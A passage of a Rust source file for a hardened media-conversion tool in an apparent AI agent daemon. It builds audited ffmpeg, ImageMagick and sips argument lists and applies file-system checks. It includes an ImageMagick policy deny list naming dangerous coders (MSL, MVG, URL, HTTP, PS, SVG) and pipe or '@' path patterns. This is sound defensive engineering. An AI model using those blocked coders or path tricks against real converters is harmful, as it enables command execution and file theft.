//! Media conversion planning (docs/specs/skills.md section 11.2).
//!
//! `convert_media` never builds a shell string from model text. [`plan`] is pure: it takes the first bytes of the
//! input file, the (already validated) [`ConvertInput`] and the converters found on this machine
//! ([`MediaTools`]) and returns the candidate commands, best engine first, each as separate argv words:
//!
//! * the engine order is `mlc_protocol::media::engine_order` on the **sniffed** input type, restricted to engines
//!   that are installed and can really do the job (sips cannot write webp or ico, nor fit into a box);
//! * the input must sniff as image, audio or video: a text file named `.png` (an MSL/MVG script, an ffmpeg
//!   playlist) is refused, and SVG, PDF and HTML are never converted;
//! * ImageMagick gets the coder forced from the sniffed type (`png:in.png[0]`), a resource-limited argument list and
//!   a policy directory ([`magick_policy_xml`]) that disables the special coders; ffmpeg gets
//!   `-protocol_whitelist file`, `file:` prefixed names, no filters from the model, no output options but ours;
//! * every path is a plain relative name (letters, digits, space and `._-/+(),`), so no coder prefix, option,
//!   `@file`, `%` expansion or `[…]` frame selector can ride in a file name;
//! * [`audit_argv`] re-parses every finished argv against the grammar of its engine before it is returned.
//!
//! [`prepare`] adds the file system checks (inside the working copy after symlinks, no `.git`, no secrets, regular
//! files, overwrite rules) and reads the input head itself. Commands run through [`Cmd::exec_request`]
//! (sandboxed, network off, only the working copy writable). Also here: tool detection ([`detect_tools`]) and the
//! classification of a converter an agent starts through `bash` ([`classify_media_command`]).

use crate::classify::Class;
use crate::parse::SimpleCommand;
use crate::pathutil::{home, is_secret_path, lexical, real_path};
use crate::sandbox::ExecRequest;
use crate::shquote::sh_join;
use mlc_protocol::media::{classify, engine_order, extension_for_mime, sniff_media, ConvertInput, MediaClass, MediaEngine, MediaTool, MediaTools, AUDIO_OUT, HARD_MAX_BYTES, IMAGE_OUT, VIDEO_OUT};
use std::io::Read;
use std::path::{Path, PathBuf};
use std::time::Duration;

/// Output size caps per kind (bytes). Never above `HARD_MAX_BYTES`.
pub const IMAGE_OUTPUT_CAP: u64 = 64 * 1024 * 1024;
pub const AUDIO_OUTPUT_CAP: u64 = 100 * 1024 * 1024;
pub const VIDEO_OUTPUT_CAP: u64 = HARD_MAX_BYTES;
/// How much of the input is read for sniffing.
pub const HEAD_BYTES: usize = 4096;
/// A converter reading more than this is not asked to (the input cap).
pub const MAX_INPUT_BYTES: u64 = HARD_MAX_BYTES;

// ───────────────────────────────── sniffing ──────────────────────────────────

/// What the first bytes of an input say it is.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Sniffed {
    pub mime: &'static str,
    pub class: MediaClass,
    /// Extension of the real type (`png`, `jpg`, `heic`, `mp3`, …).
    pub ext: &'static str,
}

fn ftyp_brand(head: &[u8]) -> Option<&[u8]> {
    (head.len() >= 12 && &head[4..8] == b"ftyp").then(|| &head[8..12])
}

fn sniff_image_extra(head: &[u8]) -> Option<(&'static str, &'static str)> {
    if let Some(b) = ftyp_brand(head) {
        if matches!(b, b"heic" | b"heix" | b"heim" | b"heis" | b"hevc" | b"hevx" | b"hevm" | b"hevs" | b"mif1" | b"msf1") {
            return Some(("image/heic", "heic"));
        }
        if matches!(b, b"avif" | b"avis") {
            return Some(("image/avif", "avif"));
        }
        return None;
    }
    if head.len() >= 26 && head.starts_with(b"BM") && head[6..10] == [0, 0, 0, 0] && matches!(u32::from_le_bytes([head[14], head[15], head[16], head[17]]), 12 | 40 | 52 | 56 | 64 | 108 | 124) {
        return Some(("image/bmp", "bmp"));
    }
    if head.starts_with(b"II*\0") || head.starts_with(b"MM\0*") || head.starts_with(b"II+\0") || head.starts_with(b"MM\0+") {
        return Some(("image/tiff", "tiff"));
    }
    if head.len() >= 22 && head[..4] == [0, 0, 1, 0] && (1..=64).contains(&u16::from_le_bytes([head[4], head[5]])) && head[9] == 0 {
        return Some(("image/x-icon", "ico"));
    }
    None
}

/// Sniff an input for conversion. Only images, audio and video pass; the name is never trusted.
pub fn sniff_input(head: &[u8]) -> Result<Sniffed, String> {
    if head.is_empty() {
        return Err("the input file is empty".into());
    }
    if let Some((mime, ext)) = sniff_image_extra(head) {
        return Ok(Sniffed { mime, class: MediaClass::Image, ext });
    }
    match mlc_protocol::attachment::sniff_mime(head) {
        Some(m @ ("image/png" | "image/jpeg" | "image/gif" | "image/webp")) => {
            return Ok(Sniffed { mime: m, class: MediaClass::Image, ext: extension_for_mime(m).unwrap_or("png") });
        }
        Some("application/pdf") => return Err("PDF files are not converted (render them elsewhere)".into()),
        Some("text/html") => return Err("the input is a web page, not media".into()),
        _ => {}
    }
    if let Some(m) = sniff_media(head) {
        let class = classify(m, "");
        if matches!(class, MediaClass::Audio | MediaClass::Video) {
            return Ok(Sniffed { mime: m, class, ext: extension_for_mime(m).unwrap_or("bin") });
        }
        return Err(format!("the input is {m}, not an image, audio or video file"));
    }
    Err("the input is not an image, audio or video file (its content looks like text or an unknown format); the file name is not trusted".into())
}

// ──────────────────────────────── file names ─────────────────────────────────

/// A name that no converter can read as an option, coder prefix, `@file`, frame selector, printf pattern or glob.
fn check_file_word(w: &str, what: &str) -> Result<(), String> {
    let ok_char = |c: char| c.is_alphanumeric() || matches!(c, ' ' | '.' | '_' | '-' | '/' | '+' | '(' | ')' | ',');
    if w.is_empty() || w.len() > 400 || !w.chars().all(ok_char) {
        return Err(format!("{what} `{}` has characters a converter could misread; use letters, digits and `. _ - / + ( ) ,` and a space", crate::skill_scan::sanitize_excerpt(w)));
    }
    if w.starts_with([' ', '-', '+']) || w.ends_with([' ', '/']) || w.contains("//") || w.split('/').any(|s| s.is_empty() || s == "." || s == ".." || s.eq_ignore_ascii_case(".git") || s.ends_with(' ')) {
        return Err(format!("{what} `{w}` is not a plain relative file name"));
    }
    Ok(())
}

fn ext_of(name: &str) -> String {
    let base = name.rsplit('/').next().unwrap_or(name).to_ascii_lowercase();
    match base.rsplit_once('.') {
        Some((stem, e)) if !stem.is_empty() => e.to_string(),
        _ => String::new(),
    }
}

// ──────────────────────────────────── Cmd ────────────────────────────────────

/// One candidate command.
#[derive(Clone, Debug, PartialEq)]
pub struct Cmd {
    pub engine: MediaEngine,
    /// Absolute path of the binary.
    pub program: String,
    /// Every argument, one per element (after `program`).
    pub argv: Vec<String>,
    /// Relative names, as validated.
    pub input: String,
    pub output: String,
    pub timeout: Duration,
    /// The result may not be larger than this (also given to ffmpeg as `-fs`); the caller checks the file.
    pub max_output_bytes: u64,
    /// ImageMagick needs [`RunDirs`] (policy directory, temp directory).
    pub needs_magick_policy: bool,
    /// What was ignored or approximated (for the tool answer).
    pub notes: Vec<String>,
}

/// Where the daemon keeps ImageMagick's policy file and a private temp directory.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct RunDirs {
    /// Contains `policy.xml` written from [`magick_policy_xml`] (see [`write_magick_policy`]).
    pub magick_policy_dir: PathBuf,
    pub tmp_dir: PathBuf,
}

impl Cmd {
    /// The one bash line (every word single-quoted).
    pub fn command(&self) -> String {
        let mut w = vec![self.program.clone()];
        w.extend(self.argv.iter().cloned());
        sh_join(&w)
    }
    /// Human line for the tool result ("used ffmpeg: …"): the program's file name and the words, unquoted.
    pub fn display(&self) -> String {
        let name = self.program.rsplit('/').next().unwrap_or(&self.program);
        format!("{name} {}", self.argv.join(" "))
    }
    /// Sandboxed, network off, only `workdir` (and the sandbox temp dirs) writable, cwd `workdir`.
    pub fn exec_request(&self, workdir: &Path, dirs: Option<&RunDirs>) -> Result<ExecRequest, String> {
        let mut r = ExecRequest::new(self.command(), workdir).timeout(self.timeout).max_output(16 * 1024).network(false);
        if self.needs_magick_policy {
            let d = dirs.ok_or("ImageMagick needs its policy directory (RunDirs)")?;
            r.env.push(("MAGICK_CONFIGURE_PATH".into(), d.magick_policy_dir.to_string_lossy().into_owned()));
            r.env.push(("MAGICK_TEMPORARY_PATH".into(), d.tmp_dir.to_string_lossy().into_owned()));
            r.env.push(("MAGICK_THREAD_LIMIT".into(), "2".into()));
            r.env.push(("MAGICK_DISK_LIMIT".into(), "2GiB".into()));
        }
        Ok(r)
    }
}

/// The ImageMagick `policy.xml` the daemon writes to `RunDirs::magick_policy_dir`: the special coders that read
/// other files or the network or run programs are off, `@file` paths are off, and resources are capped. (Not
/// verified on this machine: ImageMagick is not installed here; the argv path forces coders and never needs these.)
pub fn magick_policy_xml() -> String {
    let coders = "MSL,MVG,EPHEMERAL,URL,HTTPS,HTTP,FTP,TEXT,LABEL,CAPTION,PANGO,INLINE,SHOW,WIN,X,CLIPBOARD,PS,EPS,EPSF,EPSI,EPT,PS2,PS3,XPS,PDF,SVG,MSVG,RSVG,VID,SCREENSHOT,PLASMA,GRADIENT,RADIAL-GRADIENT,PATTERN,FRACTAL,XC,CANVAS,PCD,PCDS,TXT,UBRL,HISTOGRAM,MPEG,MPG,MP4,MOV,AVI,WMV,M2V,M4V,MKV,WEBM";
    format!(
        r#"<?xml version="1.0" encoding="UTF-8"?>
<policymap>
  <policy domain="resource" name="memory" value="512MiB"/>
  <policy domain="resource" name="map" value="1GiB"/>
  <policy domain="resource" name="disk" value="2GiB"/>
  <policy domain="resource" name="time" value="60"/>
  <policy domain="resource" name="width" value="16KP"/>
  <policy domain="resource" name="height" value="16KP"/>
  <policy domain="resource" name="area" value="128MP"/>
  <policy domain="resource" name="list-length" value="32"/>
  <policy domain="resource" name="thread" value="2"/>
  <policy domain="delegate" rights="none" pattern="*"/>
  <policy domain="coder" rights="none" pattern="{{{coders}}}"/>
  <policy domain="filter" rights="none" pattern="*"/>
  <policy domain="path" rights="none" pattern="@*"/>
  <policy domain="path" rights="none" pattern="|*"/>
  <policy domain="system" name="shred" value="1"/>
</policymap>
"#
    )
}

/// Write `policy.xml` into `dir` (created if needed) when it is missing or different.
pub fn write_magick_policy(dir: &Path) -> std::io::Result<PathBuf> {
    std::fs::create_dir_all(dir)?;
    let p = dir.join("policy.xml");
    let want = magick_policy_xml();
    if std::fs::read_to_string(&p).ok().as_deref() != Some(&want) {
        std::fs::write(&p, want)?;
    }
    Ok(p)
}

// ──────────────────────────────────── plan ───────────────────────────────────

fn out_cap(class_out: MediaClass) -> u64 {
    match class_out {
        MediaClass::Image => IMAGE_OUTPUT_CAP,
        MediaClass::Audio => AUDIO_OUTPUT_CAP,
        _ => VIDEO_OUTPUT_CAP,
    }
    .min(HARD_MAX_BYTES)
}

fn out_class(ext: &str) -> MediaClass {
    if ext == "gif" || IMAGE_OUT.contains(&ext) {
        MediaClass::Image
    } else if AUDIO_OUT.contains(&ext) {
        MediaClass::Audio
    } else {
        MediaClass::Video
    }
}

fn fmt_secs(x: f64) -> String {
    let s = format!("{x:.3}");
    s.trim_end_matches('0').trim_end_matches('.').to_string()
}

/// Plan a conversion. `input_head` is the first bytes of the input file (at least [`HEAD_BYTES`] if it has that
/// many). Returns the candidates, best engine first; the caller runs the first and, when it fails or leaves no
/// output, the next. Paths in the commands are the validated relative names: run them with cwd = the working copy.
pub fn plan(input_head: &[u8], input: &ConvertInput, tools: &MediaTools) -> Result<Vec<Cmd>, String> {
    let c = input.validate()?;
    check_file_word(&c.input, "input")?;
    check_file_word(&c.output, "output")?;
    let sn = sniff_input(input_head)?;
    let oext = ext_of(&c.output);
    let ocls = out_class(&oext);
    let in_ext = sn.ext;
    // A claimed extension that contradicts the content is fine (the content wins), but say so.
    let claimed = ext_of(&c.input);
    let mut base_notes = Vec::new();
    let claimed_class = classify("", &c.input);
    if !claimed.is_empty() && claimed_class != sn.class {
        base_notes.push(format!("the input is named .{claimed} but its content is {} ({}); the content was used", sn.class.label(), sn.mime));
    }

    let order = engine_order(&format!("in.{in_ext}"), &c.output);
    if order.is_empty() {
        return Err(format!("no converter handles {in_ext} to {oext} (convert_media does image to image, video to image, audio to audio, video to video or audio)"));
    }
    let mut cmds = Vec::new();
    let mut skipped: Vec<String> = Vec::new();
    for engine in &order {
        let Some(tool) = tools.find(*engine) else { continue };
        let built = match engine {
            MediaEngine::Magick => build_magick(tool, &c, &sn, &oext),
            MediaEngine::Sips => build_sips(tool, &c, &oext),
            MediaEngine::Ffmpeg => build_ffmpeg(tool, &c, &sn, &oext, ocls),
        };
        match built {
            Ok(mut cmd) => {
                cmd.notes.splice(0..0, base_notes.iter().cloned());
                audit_argv(cmd.engine, &cmd.argv).map_err(|e| format!("internal: built an unsafe {} command ({e})", cmd.engine.label()))?;
                cmds.push(cmd);
            }
            Err(why) => skipped.push(format!("{}: {why}", engine.label())),
        }
    }
    if cmds.is_empty() {
        let need: Vec<&str> = order.iter().map(|e| e.label()).collect();
        let mut msg = format!("no converter for {in_ext} to {oext}: {}; this conversion needs {}", tools.summary(), need.join(" or "));
        if !skipped.is_empty() {
            msg.push_str(&format!(" ({})", skipped.join("; ")));
        }
        return Err(msg);
    }
    Ok(cmds)
}

fn magick_coder(ext: &str) -> Option<&'static str> {
    Some(match ext {
        "png" => "png",
        "jpg" | "jpeg" => "jpeg",
        "gif" => "gif",
        "webp" => "webp",
        "bmp" => "bmp",
        "tif" | "tiff" => "tiff",
        "ico" => "ico",
        "heic" => "heic",
        "avif" => "avif",
        _ => return None,
    })
}

fn build_magick(tool: &MediaTool, c: &ConvertInput, sn: &Sniffed, oext: &str) -> Result<Cmd, String> {
    let ic = magick_coder(sn.ext).ok_or_else(|| format!("no coder for {}", sn.ext))?;
    let oc = magick_coder(oext).ok_or_else(|| format!("cannot write {oext}"))?;
    let mut a: Vec<String> = ["-limit", "memory", "512MiB", "-limit", "map", "1GiB", "-limit", "disk", "2GiB", "-limit", "time", "60", "-limit", "width", "16KP", "-limit", "height", "16KP", "-quiet"].map(String::from).to_vec();
    a.push(format!("{ic}:{}[0]", c.input));
    a.push("-auto-orient".into());
    let mut notes = Vec::new();
    if let Some(r) = &c.resize {
        a.push("-resize".into());
        a.push(r.clone());
    }
    if let Some(q) = c.quality {
        if matches!(oc, "jpeg" | "webp" | "heic") {
            a.push("-quality".into());
            a.push(q.to_string());
        } else {
            notes.push(format!("quality is ignored for {oext}"));
        }
    }
    if sn.ext == "gif" && matches!(oc, "gif" | "webp") {
        notes.push("only the first frame of an animation is converted".into());
    }
    a.push(format!("{oc}:{}", c.output));
    Ok(Cmd { engine: MediaEngine::Magick, program: tool.path.clone(), argv: a, input: c.input.clone(), output: c.output.clone(), timeout: Duration::from_secs(60), max_output_bytes: out_cap(MediaClass::Image), needs_magick_policy: true, notes })
}

fn build_sips(tool: &MediaTool, c: &ConvertInput, oext: &str) -> Result<Cmd, String> {
    let fmt = match oext {
        "jpg" | "jpeg" => "jpeg",
        "png" => "png",
        "gif" => "gif",
        "bmp" => "bmp",
        "tif" | "tiff" => "tiff",
        "heic" => "heic",
        other => return Err(format!("cannot write {other}")),
    };
    let mut a: Vec<String> = vec!["-s".into(), "format".into(), fmt.into()];
    let mut notes = Vec::new();
    if let Some(q) = c.quality {
        if matches!(fmt, "jpeg" | "heic") {
            a.extend(["-s".into(), "formatOptions".into(), q.to_string()]);
        } else {
            notes.push(format!("quality is ignored for {oext}"));
        }
    }
    if let Some(r) = &c.resize {
        // sips can set one dimension (keeping the aspect ratio); it cannot fit into a box or scale by percent.
        if let Some(w) = r.strip_suffix('x').filter(|w| !w.is_empty() && !r.starts_with('x')) {
            a.extend(["--resampleWidth".into(), w.to_string()]);
        } else if let Some(h) = r.strip_prefix('x') {
            a.extend(["--resampleHeight".into(), h.to_string()]);
        } else {
            return Err(format!("it cannot resize to `{r}` (only `800x` or `x600`)"));
        }
    }
    a.push(c.input.clone());
    a.push("--out".into());
    a.push(c.output.clone());
    Ok(Cmd { engine: MediaEngine::Sips, program: tool.path.clone(), argv: a, input: c.input.clone(), output: c.output.clone(), timeout: Duration::from_secs(60), max_output_bytes: out_cap(MediaClass::Image), needs_magick_policy: false, notes })
}

fn ffmpeg_scale(r: &str, video: bool) -> String {
    let auto = if video { "-2" } else { "-1" };
    if let Some(n) = r.strip_suffix('%') {
        return format!("scale=trunc(iw*{n}/200)*2:trunc(ih*{n}/200)*2");
    }
    let (w, h) = r.split_once('x').unwrap_or((r, ""));
    match (w.is_empty(), h.is_empty()) {
        (false, false) => format!("scale={w}:{h}:force_original_aspect_ratio=decrease{}", if video { ":force_divisible_by=2" } else { "" }),
        (false, true) => format!("scale={w}:{auto}"),
        _ => format!("scale={auto}:{h}"),
    }
}

fn build_ffmpeg(tool: &MediaTool, c: &ConvertInput, sn: &Sniffed, oext: &str, ocls: MediaClass) -> Result<Cmd, String> {
    let in_video = sn.class == MediaClass::Video;
    let cap = out_cap(ocls);
    let mut pre: Vec<String> = ["-hide_banner", "-nostdin", "-loglevel", "error", "-protocol_whitelist", "file", "-max_alloc", "1073741824"].map(String::from).to_vec();
    let mut post: Vec<String> = vec!["-sn".into(), "-dn".into()];
    let mut notes = Vec::new();
    let mut vf: Vec<String> = Vec::new();
    let timeout;
    match ocls {
        MediaClass::Image => {
            let gif_from_video = in_video && oext == "gif";
            if in_video {
                let at = c.at_seconds.unwrap_or(1.0);
                pre.extend(["-ss".into(), fmt_secs(at)]);
            } else if c.at_seconds.is_some() {
                notes.push("at_seconds only applies to video".into());
            }
            post.push("-an".into());
            if gif_from_video {
                vf.push("fps=10".into());
                let secs = c.max_seconds.unwrap_or(10.0);
                post.extend(["-t".into(), fmt_secs(secs)]);
                if c.max_seconds.is_none() {
                    notes.push("an animated gif is cut at 10 seconds (set max_seconds)".into());
                }
                timeout = Duration::from_secs(120);
            } else {
                post.extend(["-frames:v".into(), "1".into()]);
                timeout = Duration::from_secs(60);
            }
            if let Some(r) = &c.resize {
                vf.push(ffmpeg_scale(r, false));
            }
            if let Some(q) = c.quality {
                match oext {
                    "jpg" | "jpeg" => post.extend(["-q:v".into(), (31 - (q as i32 - 1) * 29 / 99).clamp(2, 31).to_string()]),
                    "webp" => post.extend(["-q:v".into(), q.to_string()]),
                    _ => notes.push(format!("quality is ignored for {oext}")),
                }
            }
        }
        MediaClass::Audio => {
            if in_video && c.at_seconds.is_some() {
                notes.push("at_seconds only applies to video to image".into());
            }
            post.push("-vn".into());
            if let Some(s) = c.max_seconds {
                post.extend(["-t".into(), fmt_secs(s)]);
            }
            if c.resize.is_some() {
                notes.push("resize does not apply to audio".into());
            }
            if let Some(q) = c.quality {
                match oext {
                    "mp3" => post.extend(["-q:a".into(), (9 - (q as i32 - 1) * 9 / 99).clamp(0, 9).to_string()]),
                    "m4a" | "aac" | "ogg" | "opus" => post.extend(["-b:a".into(), format!("{}k", 32 + (q as u32 - 1) * 288 / 99)]),
                    _ => notes.push(format!("quality is ignored for {oext} (lossless)")),
                }
            }
            timeout = Duration::from_secs(120);
        }
        _ => {
            if !in_video {
                return Err("only a video can become a video".into());
            }
            if let Some(s) = c.max_seconds {
                post.extend(["-t".into(), fmt_secs(s)]);
            }
            if let Some(r) = &c.resize {
                vf.push(ffmpeg_scale(r, true));
            }
            if c.quality.is_some() {
                notes.push("quality is ignored for video (the encoder's default is used)".into());
            }
            timeout = Duration::from_secs(300);
        }
    }
    if !vf.is_empty() {
        post.extend(["-vf".into(), vf.join(",")]);
    }
    post.extend(["-fs".into(), cap.to_string(), "-y".into(), format!("file:{}", c.output)]);
    let mut a = pre;
    a.extend(["-i".into(), format!("file:{}", c.input)]);
    a.extend(post);
    Ok(Cmd { engine: MediaEngine::Ffmpeg, program: tool.path.clone(), argv: a, input: c.input.clone(), output: c.output.clone(), timeout, max_output_bytes: cap, needs_magick_policy: false, notes })
}

// ───────────────────────────────────── audit ─────────────────────────────────

fn is_uint(s: &str, max_len: usize) -> bool { !s.is_empty() && s.len() <= max_len && s.bytes().all(|b| b.is_ascii_digit()) }

fn safe_path_arg(s: &str) -> bool { check_file_word(s, "path").is_ok() }

fn resize_ok(s: &str) -> bool {
    if let Some(n) = s.strip_suffix('%') {
        return is_uint(n, 4);
    }
    match s.split_once('x') {
        Some((w, h)) => (w.is_empty() || is_uint(w, 5)) && (h.is_empty() || is_uint(h, 5)) && !(w.is_empty() && h.is_empty()),
        None => false,
    }
}

/// Re-parse a finished argv (without the program) against the grammar of its engine; anything else is an error.
/// This is defence in depth: [`plan`] only builds words of these shapes, and a future edit that lets a model
/// string into another slot fails here and in the tests.
pub fn audit_argv(engine: MediaEngine, argv: &[String]) -> Result<(), String> {
    if argv.iter().any(|a| a.chars().any(|c| c.is_control())) {
        return Err("control character in an argument".into());
    }
    let mut it = argv.iter().map(String::as_str).peekable();
    let bad = |a: &str| Err(format!("`{}` is not an allowed argument", crate::skill_scan::sanitize_excerpt(a)));
    match engine {
        MediaEngine::Magick => {
            let mut positional = Vec::new();
            while let Some(a) = it.next() {
                match a {
                    "-limit" => {
                        let (Some(n), Some(v)) = (it.next(), it.next()) else { return bad(a) };
                        let digits = v.bytes().take_while(u8::is_ascii_digit).count();
                        let unit_ok = digits > 0 && v.len() - digits <= 3 && v[digits..].bytes().all(|b| b.is_ascii_alphabetic());
                        if !matches!(n, "memory" | "map" | "disk" | "time" | "width" | "height") || !unit_ok {
                            return bad(n);
                        }
                    }
                    "-quiet" | "-auto-orient" => {}
                    "-resize" => match it.next() {
                        Some(v) if resize_ok(v) => {}
                        Some(v) => return bad(v),
                        None => return bad(a),
                    },
                    "-quality" => match it.next() {
                        Some(v) if is_uint(v, 3) => {}
                        Some(v) => return bad(v),
                        None => return bad(a),
                    },
                    _ if a.starts_with('-') || a.starts_with('+') => return bad(a),
                    _ => positional.push(a),
                }
            }
            let coders = ["png", "jpeg", "gif", "webp", "bmp", "tiff", "ico", "heic", "avif"];
            let [i, o] = positional.as_slice() else { return Err("expected one input and one output".into()) };
            let (ic, ip) = i.split_once(':').ok_or("input without a forced coder")?;
            let ip = ip.strip_suffix("[0]").ok_or("input without the [0] frame selector")?;
            let (oc, op) = o.split_once(':').ok_or("output without a forced coder")?;
            if !coders.contains(&ic) || !coders.contains(&oc) || !safe_path_arg(ip) || !safe_path_arg(op) {
                return bad(i);
            }
            Ok(())
        }
        MediaEngine::Sips => {
            let (mut fmt, mut positional, mut out) = (None, Vec::new(), None);
            while let Some(a) = it.next() {
                match a {
                    "-s" => match (it.next(), it.next()) {
                        (Some("format"), Some(v)) if matches!(v, "jpeg" | "png" | "gif" | "bmp" | "tiff" | "heic") => fmt = Some(v),
                        (Some("formatOptions"), Some(v)) if is_uint(v, 3) => {}
                        _ => return bad(a),
                    },
                    "--resampleWidth" | "--resampleHeight" => match it.next() {
                        Some(v) if is_uint(v, 5) => {}
                        _ => return bad(a),
                    },
                    "--out" => out = it.next(),
                    _ if a.starts_with('-') => return bad(a),
                    _ => positional.push(a),
                }
            }
            let (Some(_), [i], Some(o)) = (fmt, positional.as_slice(), out) else { return Err("expected -s format, one input and --out".into()) };
            if !safe_path_arg(i) || !safe_path_arg(o) {
                return bad(i);
            }
            Ok(())
        }
        MediaEngine::Ffmpeg => {
            let (mut inputs, mut output, mut protocol_ok) = (0, None, false);
            while let Some(a) = it.next() {
                match a {
                    "-hide_banner" | "-nostdin" | "-sn" | "-dn" | "-an" | "-vn" | "-y" => {}
                    "-loglevel" => {
                        if it.next() != Some("error") {
                            return bad(a);
                        }
                    }
                    "-protocol_whitelist" => {
                        if it.next() != Some("file") {
                            return bad(a);
                        }
                        protocol_ok = true;
                    }
                    "-max_alloc" | "-fs" | "-q:a" | "-q:v" => match it.next() {
                        Some(v) if is_uint(v, 12) => {}
                        _ => return bad(a),
                    },
                    "-ss" | "-t" => match it.next() {
                        Some(v) if !v.is_empty() && v.len() <= 12 && v.bytes().all(|b| b.is_ascii_digit() || b == b'.') => {}
                        _ => return bad(a),
                    },
                    "-frames:v" => {
                        if it.next() != Some("1") {
                            return bad(a);
                        }
                    }
                    "-b:a" => match it.next() {
                        Some(v) if v.strip_suffix('k').is_some_and(|n| is_uint(n, 3)) => {}
                        _ => return bad(a),
                    },
                    "-vf" => match it.next() {
                        Some(v) if v.split(',').all(filter_ok) => {}
                        _ => return bad(a),
                    },
                    "-i" => match it.next().and_then(|v| v.strip_prefix("file:")) {
                        Some(p) if safe_path_arg(p) => inputs += 1,
                        _ => return bad(a),
                    },
                    _ if a.starts_with('-') => return bad(a),
                    _ => match a.strip_prefix("file:") {
                        Some(p) if safe_path_arg(p) && output.is_none() => output = Some(p),
                        _ => return bad(a),
                    },
                }
            }
            if inputs != 1 || output.is_none() || !protocol_ok {
                return Err("expected the protocol whitelist, one input and one output".into());
            }
            Ok(())
        }
    }
}

/// The only video filters this planner emits: `fps=N`, and `scale=` with numbers, `iw`/`ih` and `trunc`.
fn filter_ok(f: &str) -> bool {
    if let Some(n) = f.strip_prefix("fps=") {
        return is_uint(n, 3);
    }
    let Some(args) = f.strip_prefix("scale=") else { return false };
    let args = args.strip_suffix(":force_divisible_by=2").unwrap_or(args);
    let args = args.strip_suffix(":force_original_aspect_ratio=decrease").unwrap_or(args);
    let parts: Vec<&str> = args.split(':').collect();
    parts.len() == 2
        && parts.iter().all(|p| {
            matches!(*p, "-1" | "-2") || is_uint(p, 5) || (p.starts_with("trunc(iw*") || p.starts_with("trunc(ih*")) && p.bytes().all(|b| b.is_ascii_digit() || matches!(b, b't' | b'r' | b'u' | b'n' | b'c' | b'(' | b')' | b'i' | b'w' | b'h' | b'*' | b'/'))
        })
}

// ─────────────────────────── file system checks: prepare ─────────────────────

/// The checked plan for one conversion.
#[derive(Clone, Debug)]
pub struct Prepared {
    pub cmds: Vec<Cmd>,
    /// Real, absolute paths (inside the working copy).
    pub input: PathBuf,
    pub output: PathBuf,
    pub sniffed_mime: String,
    /// The output existed and will be replaced.
    pub overwrites: bool,
}

fn inside(root: &Path, p: &Path) -> bool { p.starts_with(root) }

/// Everything [`plan`] does plus the file system: the input is a regular file of the working copy (symlinks
/// resolved, no `.git`, no secrets, at most [`MAX_INPUT_BYTES`]), its head is read here, the output stays inside
/// the working copy, is not the input, replaces only a regular file, and its parent directory is created.
pub fn prepare(workdir: &Path, input: &ConvertInput, tools: &MediaTools) -> Result<Prepared, String> {
    let c = input.validate()?;
    check_file_word(&c.input, "input")?;
    check_file_word(&c.output, "output")?;
    if !workdir.is_absolute() {
        return Err("the working copy path must be absolute".into());
    }
    let wl = lexical(workdir);
    if wl == Path::new("/") || home().is_some_and(|h| wl == h) {
        return Err("the working copy is not a safe place to convert in".into());
    }
    let wreal = real_path(&wl);
    let in_abs = wl.join(&c.input);
    let in_real = real_path(&in_abs);
    if !inside(&wreal, &in_real) || in_real == wreal {
        return Err("the input is not inside your working copy (symbolic links that leave it are refused)".into());
    }
    if in_real.components().any(|c| c.as_os_str() == ".git") || is_secret_path(&in_real) {
        return Err("the input is in a protected location".into());
    }
    let meta = std::fs::metadata(&in_real).map_err(|_| format!("input `{}` does not exist", c.input))?;
    if !meta.is_file() {
        return Err(format!("input `{}` is not a regular file", c.input));
    }
    if meta.len() > MAX_INPUT_BYTES {
        return Err(format!("input is {} MB, the limit is {} MB", meta.len() / 1_000_000, MAX_INPUT_BYTES / 1_000_000));
    }
    let mut head = vec![0u8; HEAD_BYTES];
    let n = std::fs::File::open(&in_real).and_then(|mut f| f.read(&mut head)).map_err(|e| format!("cannot read the input: {e}"))?;
    head.truncate(n);

    let out_abs = wl.join(&c.output);
    let out_real = real_path(&out_abs);
    if !inside(&wreal, &out_real) || out_real == wreal {
        return Err("the output must be inside your working copy".into());
    }
    if out_real == in_real {
        return Err("the output must be a different file than the input".into());
    }
    if out_real.components().any(|c| c.as_os_str() == ".git") || is_secret_path(&out_real) {
        return Err("the output location is protected".into());
    }
    let overwrites = match std::fs::symlink_metadata(&out_abs) {
        Ok(m) if m.file_type().is_file() => {
            if out_real != out_abs && real_path(&out_abs) != out_real {
                return Err("the output goes through a symbolic link".into());
            }
            true
        }
        Ok(_) => return Err("the output exists and is not a regular file (a link or directory is never overwritten)".into()),
        Err(_) => false,
    };

    let sn = sniff_input(&head)?;
    let cmds = plan(&head, &c, tools)?;
    if let Some(parent) = out_abs.parent() {
        let pr = real_path(parent);
        if !inside(&wreal, &pr) {
            return Err("the output directory is not inside your working copy".into());
        }
        std::fs::create_dir_all(parent).map_err(|e| format!("cannot create the output directory: {e}"))?;
    }
    Ok(Prepared { cmds, input: in_real, output: out_real, sniffed_mime: sn.mime.to_string(), overwrites })
}

// ───────────────────────────────── detection ─────────────────────────────────

fn engine_binary(e: MediaEngine) -> &'static str {
    match e {
        MediaEngine::Magick => "magick",
        MediaEngine::Sips => "sips",
        MediaEngine::Ffmpeg => "ffmpeg",
    }
}

fn is_executable_file(p: &Path) -> bool {
    use std::os::unix::fs::PermissionsExt;
    std::fs::metadata(p).is_ok_and(|m| m.is_file() && m.permissions().mode() & 0o111 != 0)
}

/// The default search order: `/opt/homebrew/bin`, `/usr/local/bin`, `/usr/bin`, then every `PATH` entry.
pub fn default_search_dirs() -> Vec<PathBuf> {
    let mut v: Vec<PathBuf> = ["/opt/homebrew/bin", "/usr/local/bin", "/usr/bin"].iter().map(PathBuf::from).collect();
    if let Some(p) = std::env::var_os("PATH") {
        for d in std::env::split_paths(&p) {
            if d.is_absolute() && !v.contains(&d) {
                v.push(d);
            }
        }
    }
    v
}

/// First line of `<tool> -version` (5 s limit, own process group, tagged for sub-zero). `None` if it does not run.
fn version_of(path: &Path, flag: &str) -> Option<String> {
    use mlc_protocol::subzero::{report_spawn, tag_env_here, LifetimeKind, ProcOwner, Spawned};
    use std::os::unix::process::CommandExt;
    use std::process::{Command, Stdio};
    let owner = ProcOwner::Other("media-detect".into());
    let deadline = mlc_protocol::now_ms().saturating_add(5_000);
    let mut cmd = Command::new(path);
    cmd.arg(flag).stdin(Stdio::null()).stdout(Stdio::piped()).stderr(Stdio::null()).process_group(0);
    for (k, v) in tag_env_here(&owner, LifetimeKind::Bounded, Some(deadline), Some("media version")) {
        cmd.env(k, v);
    }
    let mut child = cmd.spawn().ok()?;
